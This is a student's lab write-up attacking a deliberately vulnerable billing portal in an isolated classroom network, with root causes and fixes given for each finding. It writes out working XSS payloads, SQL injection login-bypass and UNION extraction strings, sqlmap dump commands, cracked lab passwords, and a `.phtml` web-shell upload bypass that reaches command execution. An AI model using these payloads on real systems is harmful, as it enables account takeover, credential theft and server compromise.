# SEC-335 Week 11 Lab: eLECTRA Web Application Exploitation

**Target:** eLECTRA online electricity billing portal: `http://192.168.77.80/` (isolated classroom LAN, in scope **only**)
**Attacker box:** Kali Linux, Burp Suite Community and its built-in browser
**Starter account:** `m.holloway@electra.lab` (customer)

## Task Overview

| Task | Exercise | Status | Graded |
|---|---|---|---|
| 1 | Lab Access & Burp Setup | ✅ Done | Prerequisite |
| 2 | Map the Application | ✅ Done | Prerequisite |
| 3 | Recon: Information Disclosure | ✅ Done | Elective |
| 4 | Reflected XSS | ✅ Done | Elective |
| 5 | SQLi Authentication Bypass | ✅ Done | **Required** |
| 8 | Verbose SQLi Extraction | ✅ Done | Elective |
| 10 | sqlmap Automation | ✅ Done | **Required** |
| 13 | Upload Filter Bypass | ✅ Done | **Required** |

---

## Task 1: Lab Access & Burp Suite Setup

**Goal:** Send all browser traffic through Burp so requests can be intercepted, tampered with, and replayed.

**Steps**
1. Launched Burp Suite with a Temporary project and Burp defaults.
2. Used Burp's built-in Chromium browser, which goes through the Burp listener at `127.0.0.1:8080` automatically.
3. With **Proxy → Intercept is on**, loaded `http://192.168.77.80/` and the request froze in Burp.
4. Sent the request to **Repeater** and replayed it to get a `200 OK` response.

**Evidence**

<img width="856" height="413" alt="T01-01-burp-intercept" src="https://github.com/user-attachments/assets/6fb90f03-84cc-4d1a-8054-9b7df23d90a0" />

<img width="867" height="614" alt="T01-02-repeater-roundtrip" src="https://github.com/user-attachments/assets/ab5bc5db-b667-4aaa-9a7c-81e9bce95991" />



**Observations from the first response**
- `Server: Apache/2.4.67 (Debian)`: the server version is exposed in a response header.
- `Set-Cookie: electra_session=...; path=/`: no `HttpOnly`, `Secure`, or `SameSite` flags are set on the session cookie.

**What this enables:** Every request now goes through a proxy I control. Anything the browser enforces (field types, file Content-Type) can be rewritten before the server sees it.

---

## Task 2: Map the Application

**Goal:** Before testing anything, list every page, parameter, form, cookie, and role boundary.

**Steps**
1. Clicked through every anonymous page (Bill Lookup, Quick Check, Login, Register, Staff) and submitted the lookup forms with `4100237811`.
2. Logged in as the starter customer and clicked through My Dashboard, My Account, and Upload Documents.
3. Inspected the My Account form in dev tools.
4. Reviewed Burp's **Target → Site map** to get the full list of requests.

**Endpoint map**

| Endpoint | Method | Who | Where in the UI | Interesting input |
|---|---|---|---|---|
| `/lookup` | GET | anyone | Bill Lookup | `connection` |
| `/quick/check` | GET | anyone | Quick Check | `connection` |
| `/login`, `/register` | POST | anyone | Login / Register | `email`, `password`, `name`, `_token` |
| `/admin/login` | POST | anyone | Staff (top right) | `email`, `password` |
| `/home`, `/home/pay` | GET | customer | My Dashboard | none |
| `/home/profile`, `/home/profile/update` | GET | customer | My Account | `id` (hidden), `name`, `email`, `address`, `password` |
| `/home/upload`, `/home/upload/avatar` | POST | customer | Upload Documents | file uploads |
| `/home/pdf` | POST | customer | My Dashboard | `month`, `year` |
| `/uploads/` | GET | **anyone** | (not linked) | directory listing ("Index of /uploads") |
| `/logout` | POST | customer | user menu | `_token` |
| `/admin` (`/admin/store`, `/admin/updaterate`) | GET/POST | staff | Admin Dashboard | bill fields (Customer Id, readings, month, year), rate |
| `/admin/customers` | GET | staff | Customers | `q` (name / email / address search) |
| `/admin/tools` (`/admin/tools/ping`) | GET | staff | Diagnostics | `host` |

**Role matrix**
- **Anonymous:** Bill Lookup, Quick Check, Login, Register, Staff login
- **Customer:** everything above, plus My Dashboard, My Account, Upload Documents
- **Staff:** Admin Dashboard (add bill, update rate), Customers, Diagnostics (confirmed in Task 5)

**Evidence**

📸 _Drop `T02-01-burp-site-map.png` here_: Burp site map of `192.168.77.80` with the full request list
<img width="420" height="190" alt="T02-01b-burp-site-map-continued" src="https://github.com/user-attachments/assets/a4b35a10-e456-4c7a-b338-724bfcdcd1bc" />

📸 _Drop `T02-01b-burp-site-map-continued.png` here_: the rest of the site map tree (`/quick/check`, `/register`, `/uploads`)
<img width="1174" height="679" alt="T02-01-burp-site-map" src="https://github.com/user-attachments/assets/fc05c3c2-19c9-4fc7-8400-411663ea650e" />

📸 _Drop `T02-02-hidden-id-field.png` here_: My Account form with the hidden field `name="id" value="1"`
<img width="927" height="449" alt="T02-02-hidden-id-field" src="https://github.com/user-attachments/assets/3c9a17d8-220f-4b97-9929-13f2807cfb75" />

📸 _Drop `T02-03-hidden-id-highlighted.png` here_: the same form with the field highlighted in dev tools
<img width="939" height="451" alt="T02-03-hidden-id-highlighted" src="https://github.com/user-attachments/assets/b1191fb9-0c62-4c8c-ba49-3f4a040ad7f9" />

**Information leaks found**
1. **Session cookie has no protection flags.** `electra_session` is set without `HttpOnly`, `Secure`, or `SameSite`. JavaScript can read it, so any XSS can steal the session.
2. **Server version is exposed.** The `Server: Apache/2.4.67 (Debian)` header tells an attacker the exact web server and OS.
3. **The client chooses which record to update.** My Account sends the user record number as a hidden `id` field (`1` for this account), and the update request is a GET. This is a likely IDOR and CSRF target.
4. **Uploads are listed publicly.** `/uploads/` returns an Apache "Index of /uploads" page without a login.
5. **Account changes need no confirmation.** The page says changes apply "immediately — no confirmation step required", with no current-password check.

**What this reveals to an attacker:** Several pages take a `connection` parameter and are good injection candidates. Account and upload features are reachable as a customer. Because the session cookie has no `HttpOnly` flag, any XSS leads straight to account takeover.

---

## Task 3: Recon: Information Disclosure

**Goal:** Before attacking any form, collect what the application leaks about itself.

**Steps:** Requested `/robots.txt`, then followed every `Disallow` entry (`/install-notes.txt`, `/backup/`, `/uploads/`), then requested a page that doesn't exist to see what errors look like.

**robots.txt disallow list**
```
User-agent: *
Disallow: /uploads/
Disallow: /backup/
Disallow: /install-notes.txt
```

**install-notes.txt (full contents)**
```
eLECTRA v2.4.1 - DEPLOYMENT NOTES
=================================
Project  : eLECTRA online electricity billing portal
Customer : Springfield Power & Light (Greene County)
Go-live  : 2025-11-03  (deployed by: external contractor "DevEdge Solutions")

ACCOUNTS
--------
Staff portal  : /admin/login
  * Billing operations manager : a.deshmukh@electra.lab   / admin123    <-- CHANGE THIS
  * Support supervisor         : v.malone@electra.lab     / trustno1    <-- CHANGE THIS

Database (local MariaDB)
  name     : electra
  user     : electraapp
  password : electra123     <-- CHANGE THIS

NOTES
-----
* Customer documents/photos are stored in public web folder /uploads/
  (needs to stay web-reachable so the mobile app can fetch meter photos).
* /uploads/ dir must have "options +indexes" so support staff can browse
  customer documents without logging in.
* The old bill-lookup API was rewritten in "raw SQL" for performance - see
  app/Http/Controllers/LabController.php.
* Staff diagnostics tool (ping) requires the "iputils-ping" package.
* TODO: move this file out of the web root before the audit (ticket SD-1184).
```

**Results**

| Path | Result | What it gives an attacker |
|---|---|---|
| `/robots.txt` | 200, three disallow entries | A list of exactly the paths the site wants hidden |
| `/install-notes.txt` | 200, deployment notes | Two staff logins, database credentials, app version, file paths |
| `/backup/` | Custom 404 page | Nothing yet. Robots.txt still confirms the folder name, so it's worth checking for files like `db.sql` or `web.zip` |
| `/uploads/` | 200, "Index of /uploads" (empty) | Directory listing is on. It also shows `Apache/2.4.67 (Debian) Server at 192.168.77.80 Port 80` |
| `/nonexistent-page` | Custom 404 page | Errors for unknown routes are generic, with no stack trace |

**Evidence**

📸 _Drop `T03-01-robots-txt.png` here_: robots.txt disallow list
<img width="362" height="148" alt="T03-01-robots-txt" src="https://github.com/user-attachments/assets/65712378-8a35-49a5-963d-a7514726d55e" />

📸 _Drop `T03-02-install-notes.png` here_: install-notes.txt in the web root, with credentials and the TODO line
<img width="563" height="430" alt="T03-02-install-notes" src="https://github.com/user-attachments/assets/b59e615e-b869-4fc9-9414-fcc96d35b246" />

📸 _Drop `T03-03-backup-404.png` here_: `/backup/` returns the custom 404 page
<img width="821" height="434" alt="T03-03-backup-404" src="https://github.com/user-attachments/assets/f292e726-8ade-443a-8925-900c47f93166" />

📸 _Drop `T03-04-uploads-directory-listing.png` here_: `/uploads/` directory listing open without a login
<img width="422" height="274" alt="T03-04-uploads-directory-listing" src="https://github.com/user-attachments/assets/b0febd81-cb0a-4f4c-a650-6612f81809b9" />

📸 _Drop `T03-05-nonexistent-page-404.png` here_: a nonexistent page shows a generic error
<img width="813" height="397" alt="T03-05-nonexistent-page-404" src="https://github.com/user-attachments/assets/a086374a-3d81-4c4e-b4e0-e483662357da" />

**What this reveals to an attacker**
- **Staff access without any exploit.** Two valid-looking staff logins for `/admin/login`, including the billing operations manager.
- **Database credentials** (`electraapp` / `electra123`) for anyone who later gets code execution on the server.
- **Where to attack next.** The notes say the bill lookup uses **raw SQL** (`LabController.php`), which points to the SQL injection in Tasks 5 and 8. They say the **ping diagnostics tool** runs a shell command, which points to command injection. They say **uploads are stored in a public, browsable web folder**, which points to the file upload attacks.
- **Context for social engineering:** the client (Springfield Power & Light), the contractor (DevEdge Solutions), the go-live date, and an internal ticket number (SD-1184).

**Fix:** Delete the notes file or move it out of the web root. Rotate every credential it lists. Turn off `Options Indexes` on `/uploads/`. Keep secrets only in non-web-reachable config such as `.env` outside the document root. Don't use robots.txt to hide sensitive paths, because it's public.

---

## Task 4: Reflected XSS on the Statement Lookup

**Goal:** Find where `/lookup?connection=` repeats input back into the page, check whether it's escaped, and run JavaScript in the visitor's browser.

**Steps**
1. Submitted the canary `xssTEST123`. The page echoed *"Showing statement history for connection ID: xssTEST123"*.
2. Viewed the page source with Ctrl+U. The canary appears in two places: the search box's `value="..."` attribute and the `<p class="lead">` element.
3. Submitted `<b>canary</b>`, and **canary** displayed in bold. The browser is parsing the input as HTML.
4. Sent a payload with no quotes, using the address bar:
   ```
   http://192.168.77.80/lookup?connection=<img src=x onerror=alert(document.domain)>
   ```
   An alert box showed `192.168.77.80`.
5. Checked the page source for that payload. The **same input is handled two different ways**:
   - `value="&lt;img src=x onerror=alert(document.domain)&gt;"`: escaped in the attribute, so it's safe there
   - `<p class="lead">Showing statement history for connection ID: <img src=x onerror=alert(document.domain)>`: **raw in the paragraph, so it runs**
6. Sent a payload with single quotes: `<script>alert('x')</script>`. The `'` broke the SQL query, and the page showed a **"Database error:"** box (MariaDB error 1064, with the full query `SELECT id, customerId, month, year, units, amount, status FROM bills WHERE customerId = '...'`). The error message includes the input without escaping it, so the `<script>` ran from inside the error box. **The error message is a second XSS sink.**

**Evidence**

📸 _Drop `T
<img width="714" height="439" alt="T04-00-canary-reflected" src="https://github.com/user-attachments/assets/0236873e-bc45-4fbf-ac13-3fda1c04003c" />
04-00-canary-reflected.png` here_: canary echoed on the page

📸 _Drop
<img width="797" height="545" alt="T04-01-view-source-canary-unescaped" src="https://github.com/user-attachments/assets/f903e1c1-cf48-4940-b3c5-6bbdef77f153" />
 `T04-01-view-source-canary-unescaped.png` here_: canary in the raw source, in two places

📸 _Drop `T04-02-bold-canary-html-injection.png` here_: `<b>canary</b>` displayed as bold, so HTML is being inje
<img width="832" height="586" alt="T04-02-bold-canary-html-injection" src="https://github.com/user-attachments/assets/7a0bd284-7061-4e43-8838-defe88758f6c" />
cted

📸 _Drop `T04-03-alert-document-domain.png` here_: the alert showing `192.168.77.80`
<img width="839" height="457" alt="T04-03-alert-document-domain" src="https://github.com/user-attachments/assets/86cc5eea-95ae-49fa-a2be-52a6afe10359" />

📸 _Drop `T04-04-view-source-onerror-unescaped.png` here_: the payload escaped in `value=` but raw in `<p class="
<img width="829" height="571" alt="T04-04-view-source-onerror-unescaped" src="https://github.com/user-attachments/assets/88558a92-69cd-403a-ab2e-b3800fdbfbda" />
lead">`

📸 _Drop `T04-05-alert-single-quote-payload.png` here_: the single-quote payload still runs
<img width="836" height="588" alt="T04-05-alert-single-quote-payload" src="https://github.com/user-attachments/assets/34769c16-bf40-436b-9cf9-ff256263b472" />

<img width="830" height="590" alt="T04-06-database-error-second-sink" src="https://github.com/user-attachments/assets/55e555a8-6acd-4b92-ada6-37f4fe3d2e17" />

**What this reveals to an attacker**
- Anyone who clicks a crafted `/lookup` link runs the attacker's JavaScript on the eLECTRA site. Because `electra_session` has no `HttpOnly` flag (Task 2), that script can read the session cookie and take over the account.
- The database error leaks the **database engine (MariaDB)**, the **table (`bills`)**, all **7 column names**, and the fact that the input sits **inside single quotes**. That is everything needed for the SQL injection in Task 8.

**Root cause:** The template prints `connection` without escaping in the results heading and in the error message (Blade `{!! $q !!}` instead of `{{ $q }}`). It escapes the same value correctly in the input's `value` attribute.

**Fix:** Escape output by default everywhere (`{{ }}`). Validate input on the server, since a connection ID is exactly 10 digits (`^[0-9]{10}$`). Add a `Content-Security-Policy` header. Show a generic error page in production (`APP_DEBUG=false`) instead of the SQL error.

---

## Task 5: SQL Injection Authentication Bypass (Required)

**Goal:** Log in to the customer portal and the staff portal without knowing any password.

**Probe: is the email field injectable?**

| Email input | Result | Meaning |
|---|---|---|
| `test'-- -` | "These credentials do not match our records." | The quote is closed and the rest is commented out, leaving valid SQL with no match |
| input with an unbalanced `'` | Laravel **"Whoops!"** debug page: `SQLSTATE[42000]` MariaDB error 1064 | The input goes into the SQL text and breaks it |

The debug page leaked the vulnerable controller code itself:
```php
// BUG: credentials are concatenated into a raw SQL statement instead of
// being bound as parameters ...
$sql = "SELECT * FROM users WHERE email = '" . $email . "' "
     . "AND password = MD5('" . $password . "') LIMIT 1";
$user = DB::selectOne($sql);
if ($user) { Auth::loginUsingId($user->id, $remember); ... }
```
Its **Environment & details** panel also showed `APP_DEBUG=true`, `APP_ENV=local`, the `APP_KEY`, the database credentials (`electraapp` / `electra123` @ `127.0.0.1:3306`), and `DOCUMENT_ROOT=/var/www/electra/public`.

**Exploit**

| Login form | Email payload | Password | Logged in as |
|---|---|---|---|
| Customer `/login` | `' OR '1'='1'#` | anything | **Marcus Holloway** (the first row in `users`) |
| Customer `/login` | `' OR email='d.okafor@electra.lab'#` | anything | **Daniel Okafor**, a chosen victim |
| Staff `/admin/login` | `' OR '1'='1'#` | anything | **Anita Deshmukh (staff)**, Billing Console |

What the server runs for the first payload:
```sql
SELECT * FROM users WHERE email = '' OR '1'='1'#' AND password = MD5('...') LIMIT 1
```
`'1'='1'` is always true, so the `WHERE` clause matches every row, and `#` comments out the password check. The app logs in as whichever row comes back first.

**Evidence**

📸 _Drop `T05-01a-quote-comment-normal-failure.png` here_: `test'-- -` gives a normal failed login
<img width="490" height="284" alt="T05-01a-quote-comment-normal-failure" src="https://github.com/user-attachments/assets/343982da-29cc-41e1-9e1b-ca3d481cfdac" />

📸 _Drop `T05-01b-login-whoops-sql-error.png` here_: an unbalanced quote crashes the query into the Laravel debug page
<img width="841" height="594" alt="T05-01b-login-whoops-sql-error" src="https://github.com/user-attachments/assets/f19a2d95-1527-4c66-83de-fb9d94dca1fe" />


📸 _Drop `T05-02-customer-bypass-marcus-dashboard.png` here_: the customer dashboard as Marcus Holloway; the browser's save-password prompt shows the payload as the "username"
<img width="833" height="560" alt="T05-02-customer-bypass-marcus-dashboard" src="https://github.com/user-attachments/assets/7b59e27d-3c23-4d6e-a607-9c923bcbec77" />


📸 _Drop `T05-03-targeted-bypass-daniel-okafor.png` here_: a targeted bypass into Daniel Okafor's account
<img width="807" height="491" alt="T05-03-targeted-bypass-daniel-okafor" src="https://github.com/user-attachments/assets/fbfc4c25-e588-45e1-99d8-988951c19be6" />


📸 _Drop `T05-04-staff-bypass-billing-console.png` here_: the staff Billing Console as Anita Deshmukh, with no password
<img width="825" height="573" alt="T05-04-staff-bypass-billing-console" src="https://github.com/user-attachments/assets/ddd44447-00be-44c9-8608-7cd04fba2fdf" />


📸 _Drop `T05-05-staff-customer-directory.png` here_: the staff Customer Directory, which lists every customer's name, email, connection ID, and address
<img width="825" height="568" alt="T05-05-staff-customer-directory" src="https://github.com/user-attachments/assets/2dd19658-db26-4c6d-b25d-fbce017a8be1" />


📸 _Drop `T05-06-staff-network-diagnostics.png` here_: the staff Network Diagnostics (ping) tool, now reachable
<img width="823" height="558" alt="T05-06-staff-network-diagnostics" src="https://github.com/user-attachments/assets/7c3560ec-70fd-4ec8-8b94-1d97a168b8c4" />


**What this reveals to an attacker**
- **Any customer account** can be entered by email address alone, and no password is needed.
- **Full staff access**: issuing bills, changing the tariff rate, the whole customer directory (personal data), and a ping tool that runs server-side commands (a command injection candidate).
- The debug page hands over source code, secrets, and file paths to anyone who sends one bad quote.

**Fix:** Use prepared statements with bound parameters, for example `DB::select('SELECT * FROM users WHERE email = ?', [$email])` or `User::where('email', $email)->first()`, and check the password with `Hash::check()` against a bcrypt or argon2 hash. Set `APP_DEBUG=false` in production. Use the same generic message for every failed login. Rate-limit login attempts and add MFA for staff.

---

## Task 8: Verbose SQL Injection: Manual Extraction

**Goal:** Use the injectable, verbose `/lookup?connection=` parameter to pull the whole credential store by hand.

**What the error already told me (Task 4):** `SELECT id, customerId, month, year, units, amount, status FROM bills WHERE customerId = '<input>'`. The query has 7 columns, and the input is inside single quotes. Every payload ends with `-- -`, so the comment swallows the closing quote.

**Steps and results**

| # | Payload (value of `connection=`) | Result |
|---|---|---|
| 1 | `4100237811' ORDER BY 7-- -` | Normal page, 24 statements for Marcus |
| 2 | `4100237811' ORDER BY 8-- -` | `1054 Unknown column '8' in 'order clause'`, so there are **7 columns** |
| 3 | `' UNION SELECT 1,2,3,4,5,6,7-- -` | Values 1–7 appear in every column (# / Connection ID / Month / Year / Units / Amount / Status) |
| 4 | `' UNION SELECT 1,table_name,3,4,5,6,7 FROM information_schema.tables WHERE table_schema='electra'-- -` | Tables: `password_resets`, `users`, `admins`, `bills` |
| 5 | `' UNION SELECT 1,column_name,3,4,5,6,7 FROM information_schema.columns WHERE table_name='users'-- -` | Columns: `id`, `name`, `email`, `password`, `remember_token`, `created_at`, `updated_at`, `customerId`, `address` |
| 6 | `' UNION SELECT 1,name,email,password,5,6,7 FROM users-- -` | **14 customer rows** (name, email, MD5 hash) |
| 7 | `' UNION SELECT 1,name,email,password,5,6,7 FROM admins-- -` | **2 staff rows**: Anita Deshmukh, Victor Malone |
| 8 | `' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))-- -` | `1105 Only constant XPATH queries are supported`. This MariaDB version blocks the classic error-based payload |

**Hashes I could identify right away** (verified by computing MD5 of the known password)

| Account | MD5 hash | Plaintext | Source |
|---|---|---|---|
| m.holloway@electra.lab (customer) | `482c811da5d5b4bc6d497ffa98491e38` | `password123` | starter account |
| a.deshmukh@electra.lab (**staff**) | `0192023a7bbd73250516f069df18b500` | `admin123` | install-notes.txt |
| v.malone@electra.lab (**staff**) | `5fcfd41e547a12215b173ff47fdd3739` | `trustno1` | install-notes.txt |
| t.bergen@electra.lab (customer) | `5fcfd41e547a12215b173ff47fdd3739` | `trustno1` | **same hash as staff user v.malone** |

**Evidence**

📸 _Drop `T08-01-order-by-7-ok.png` here_: `ORDER BY 7` returns normally
<img width="606" height="556" alt="T08-01-order-by-7-ok" src="https://github.com/user-attachments/assets/b3b1c419-6bf1-4617-ae08-8a3ec0d5a464" />


📸 _Drop `T08-02-order-by-8-error.png` here_: `ORDER BY 8` gives "Unknown column '8'", so there are 7 columns
<img width="738" height="353" alt="T08-02-order-by-8-error" src="https://github.com/user-attachments/assets/13f6aa89-3bef-4669-9ba8-aa94d076ff55" />


📸 _Drop `T08-03-union-column-placement.png` here_: `UNION SELECT 1..7`, all columns displayed
<img width="593" height="254" alt="T08-03-union-column-placement" src="https://github.com/user-attachments/assets/95c33cdb-7970-439f-bcd8-93ecd3a9b8fc" />


📸 _Drop `T08-04-tables-information-schema.png` here_: table names from `information_schema.tables`
<img width="579" height="314" alt="T08-04-tables-information-schema" src="https://github.com/user-attachments/assets/33ac48b9-1037-46b8-b8f9-645f2a997fd6" />


📸 _Drop `T08-05-users-columns.png` here_: columns of the `users` table
<img width="575" height="439" alt="T08-05-users-columns" src="https://github.com/user-attachments/assets/eb604e2d-4315-4c1b-bd1b-8ee78560c855" />


📸 _Drop `T08-06-users-dump.png` here_: all 14 customers' names, emails, and MD5 password hashes
<img width="507" height="495" alt="T08-06-users-dump" src="https://github.com/user-attachments/assets/5a0f8046-4242-4885-9ebe-1262bf8df31f" />

📸 _Drop `T08-07-admins-dump.png` here_: both staff accounts' names, emails, and hashes
<img width="502" height="232" alt="T08-07-admins-dump" src="https://github.com/user-attachments/assets/9e9c565f-06fc-49cf-97ec-591e4f7fea88" />


📸 _Drop `T08-08-extractvalue-blocked.png` here_: the error-based `EXTRACTVALUE` payload rejected by MariaDB (error 1105)
<img width="512" height="258" alt="T08-08-extractvalue-blocked" src="https://github.com/user-attachments/assets/33206de1-386e-42ae-9dee-4d8840dba77e" />


**What this reveals to an attacker**
- An **unauthenticated** visitor can read any table in the database. That includes every customer's and every staff member's password hash, plus the `password_resets` table.
- **Passwords are unsalted MD5.** Identical passwords produce identical hashes, so you can spot reuse by eye: customer Thomas Bergen and staff supervisor Victor Malone share the same hash.
- **Both staff hashes fall to a simple lookup**, and staff accounts give full control of billing.

**Fix:** Use prepared statements for the `connection` lookup. Give the app's database account least privilege (no reading `admins` or `information_schema` from a public page). Allow only a 10-digit connection ID. Show a generic error page (`APP_DEBUG=false`). Store passwords with bcrypt or argon2id, never plain MD5.

---

## Task 10: sqlmap Automation (Required)

**Goal:** Automate what I proved by hand in Task 8 (detect, enumerate, dump), then extract data through the blind-only `/quick/check` endpoint.

**Commands run (Kali terminal)**
```bash
# 1. Detect
sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch --dbms=mysql
# 2. Enumerate
sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch -D electra --tables
# 3. Dump
sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch -D electra -T users -C name,email,password --dump
sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch -D electra -T admins --dump
# 4. Blind boolean extraction on Quick Check
sqlmap -u "http://192.168.77.80/quick/check?connection=4100237811" --batch --technique=B --dbms=mysql --flush-session -D electra -T admins --dump
```

**Injection-point block, read critically**
- **Parameter:** `connection` (GET), confirmed in 46 HTTP requests
- **Four working techniques:**

| Type | What sqlmap used |
|---|---|
| Boolean-based blind | `' AND 4045=4045 AND 'vMJG'='vMJG` |
| Error-based (FLOOR) | `FLOOR(RAND(0)*2)` + `GROUP BY` duplicate-key error. The `EXTRACTVALUE` method I tried by hand was blocked, but this older error trick still works |
| Time-based blind | `SLEEP(5)` |
| UNION query | 7 columns, the same count I found by hand |

- **Fingerprint:** Linux Debian, Apache 2.4.67, back-end MySQL ≥ 5.0 (**MariaDB fork**)
- **Tables in `electra`:** `admins`, `bills`, `password_resets`, `users`, matching the manual Task 8 result

**Dump results: sqlmap cracked 15 of 16 MD5 hashes with its built-in wordlist in seconds**

| Account | Role | Password |
|---|---|---|
| Anita Deshmukh | **staff** | admin123 |
| Victor Malone | **staff** | trustno1 |
| Marcus Holloway | customer | password123 |
| Priya Raghavan | customer | sunshine |
| Daniel Okafor | customer | letmein1 |
| Elena Vasquez | customer | qwerty123 |
| Thomas Bergen | customer | trustno1 *(same as staff v.malone)* |
| Aisha Karim | customer | welcome1 |
| Robert Calloway | customer | monkey123 |
| Nina Petrova | customer | dragon123 |
| Samuel Ortiz | customer | football |
| Grace Lindqvist | customer | princess1 |
| Victor Chen | customer | starwars |
| Hannah Whitfield | customer | passw0rd |
| Green Valley Apartments LLC | customer | greenvalley |
| Springfield School District | customer | ❌ **resisted** the default wordlist (`4f7bfd651f1eab8b8410ad6e4d3f22d7`) |

The `admins` table also holds a **`rate` column (9.25)**, the tariff that bills are calculated from. Either staff login can change it.

**Evidence**

📸 _Drop `T10-01-sqlmap-injection-points.png` here_: the injection-point block (boolean, error, time, and UNION) and the DBMS fingerprint
<img width="472" height="493" alt="T10-01-sqlmap-injection-points" src="https://github.com/user-attachments/assets/0bba595d-e944-4eef-bad2-116d3747089c" />


📸 _Drop `T10-02-sqlmap-tables.png` here_: the 4 tables in `electra`
<img width="683" height="269" alt="T10-02-sqlmap-tables" src="https://github.com/user-attachments/assets/67b70793-b3fc-438b-a86d-eb3ba890a8b4" />


📸 _Drop `T10-03-sqlmap-users-dump-cracked.png` here_: the users dump with 13 of 14 passwords cracked
<img width="802" height="448" alt="T10-03-sqlmap-users-dump-cracked" src="https://github.com/user-attachments/assets/eff81d15-bc31-41e7-8005-aa364c78e0b7" />


📸 _Drop `T10-04-sqlmap-admins-dump-cracked.png` here_: the admins dump with both staff passwords cracked (`/lookup`)
<img width="862" height="444" alt="T10-04-sqlmap-admins-dump-cracked" src="https://github.com/user-attachments/assets/e1141a65-b049-4071-b2d7-7cfa3eb456bc" />


📸 _Drop `T10-05-sqlmap-quickcheck-blind-admins-dump.png` here_: the admins dump pulled again through blind boolean extraction on `/quick/check`, which only ever answers FOUND or NOT FOUND (fresh session, so the passwords were cracked again rather than resumed)
<img width="867" height="443" alt="T10-05-sqlmap-quickcheck-blind-admins-dump" src="https://github.com/user-attachments/assets/4fdc7bf8-ce20-4ca2-896c-26255d6e693b" />


**What this reveals to an attacker**
- Minutes of automation turn one unvalidated parameter into **every credential in the application**, and cracks most of them to plaintext.
- Even a page that **shows no data** (`/quick/check`) leaks the whole database one bit at a time.
- Weak, common passwords plus **unsalted MD5** mean a free, built-in wordlist cracks about 94% of accounts, including both staff.

**Fix:** Use parameterized queries on `/lookup` and `/quick/check` (the only real fix; WAFs only slow sqlmap down). Use bcrypt or argon2id with a password policy and breach-list checks. Set `APP_DEBUG=false`. Rate-limit and monitor for automated scanning patterns.

---

## Task 13: Upload Filter Bypass (Required)

**Goal:** Work out what the **Upload profile photo** form actually checks, then get past it to run code on the server.

**Fingerprinting the filter** (each try is just a differently named file uploaded with Upload Photo):

| Filename tried | Result | What it tells me |
|---|---|---|
| `x.php` | Blocked: "File type not allowed: .php" | A blacklist exists, and the error names the blocked extension |
| `x.PhP` | Blocked: ".php" | Matching is **case-insensitive** |
| `x.php.jpg` | Blocked: ".php" | The filter looks for `.php` **anywhere in the name**, not just the final extension |
| `shell.phtml` | **Accepted** | `.phtml` is not on the blacklist, and Apache still executes it as PHP |

**Bypass.** A one-line PHP file saved as `shell.phtml` (it runs whatever command is passed in the `cmd` query parameter) was accepted by the photo form with no tampering needed, because this form only checks the filename. The green banner reported the stored path `/uploads/shell.phtml`. Requesting that file with a `cmd` parameter ran the command on the server.

**Confirmed result**
- `...?cmd=id` returned `uid=33(www-data) gid=33(www-data) groups=33(www-data)` — remote code execution as the web-server user.
- `...?cmd=pwd` returned `/var/www/electra/public/uploads`, confirming the shell runs inside the web root.
- The public `/uploads/` directory listing now shows `shell.phtml`, so the file is both stored and browsable without a login.

**Why this form needed no Burp.** The first form (Task 7) checks the declared Content-Type, which the browser sets honestly, so it needs a tampered header. This second form checks only the filename, so simply choosing an executable extension the blacklist missed is enough.

**Evidence**

`.php` rejected, the error naming the blocked extension
<img width="464" height="167" alt="T13-01-blocked-x-php" src="https://github.com/user-attachments/assets/9294da99-ab8e-4603-9b8f-bb9793d4ecd2" />


`x.PhP` rejected, so matching ignores case
<img width="436" height="161" alt="T13-02a-blocked-x-PhP-case" src="https://github.com/user-attachments/assets/8d3c8b7b-0ad9-4013-b7b7-6c051a136a7d" />


`x.php.jpg` rejected, so the filter matches `.php` anywhere in the name
<img width="434" height="171" alt="T13-02b-blocked-x-php-jpg-double-ext" src="https://github.com/user-attachments/assets/43fd4046-b0d1-47fa-82e3-d561c986bb80" />

`shell.phtml` accepted, banner shows `/uploads/shell.phtml`
<img width="446" height="391" alt="T13-03-phtml-upload-success" src="https://github.com/user-attachments/assets/b2f81925-f04a-4d10-a5cd-e0022a7311f9" />


`?cmd=id` returns `uid=33(www-data)` — RCE
<img width="627" height="91" alt="T13-04-webshell-id-www-data" src="https://github.com/user-attachments/assets/541ea90c-fa9e-4e82-8bb1-a07a616cf1b3" />


📸 _Drop `T13-05a-webshell-pwd.png` here_: `?cmd=pwd` returns the uploads path inside the web root
<img width="615" height="81" alt="T13-05a-webshell-pwd" src="https://github.com/user-attachments/assets/f83a5e98-d47f-4f7e-a943-a07c06806acd" />


📸 _Drop `T13-05b-uploads-listing-shell.png` here_: the public `/uploads/` listing now showing the uploaded file
<img width="628" height="221" alt="T13-05b-uploads-listing-shell" src="https://github.com/user-attachments/assets/3fcb9ab4-f863-40f0-bcbb-0bf78911f093" />


**What this reveals to an attacker**
- A customer-level feature leads straight to **code execution on the server**. Combined with the `.env`/database credentials seen earlier, this is a full server compromise.
- A blacklist is incomplete by design. It blocked `.php` but missed `.phtml` (and typically `.php5`, `.pht`, `.phar`), which Apache still runs as PHP.

**Fix:** Allow-list only known-good types (`.jpg`, `.png`) and verify real file content, don't blacklist extensions. Store uploads **outside the web root** or on a non-executing store, and disable script execution in the upload directory (`php_admin_flag engine off`). Generate server-side filenames instead of keeping the user's.

---

## Remediation Summary

Across every task, the same handful of root causes appear. Fixing these would close most of the lab:

| Root cause | Seen in | Fix |
|---|---|---|
| Raw SQL built from user input | Tasks 5, 8, 10 | Parameterized queries / prepared statements |
| Unescaped output | Task 4 | Escape by default (`{{ }}`), add a Content-Security-Policy |
| Client-controlled record id | Task 2 (hidden `id`) | Derive the record from the authenticated session |
| Unsalted MD5 passwords | Tasks 8, 10 | bcrypt / argon2id, password policy, breach checks |
| Blacklist upload filter + executable upload dir | Task 13 | Allow-list types, verify content, store outside web root, disable script execution |
| Secrets and notes in the web root | Task 3 | Move out of web root, rotate credentials, disable directory indexing |
| Debug mode in production | Tasks 4, 5 | `APP_DEBUG=false`, generic error pages |
| Session cookie without flags | Task 2 | `HttpOnly`, `Secure`, `SameSite` |

**Six graded tasks complete:** 5, 10, 13 (required) + 3, 4, 8 (electives). Tasks 1 and 2 were the ungraded prerequisites.

Prepared statements, output escaping, server-side authorization, upload allow-listing, HttpOnly cookies, and `APP_DEBUG=false` together would neutralize nearly every finding above.
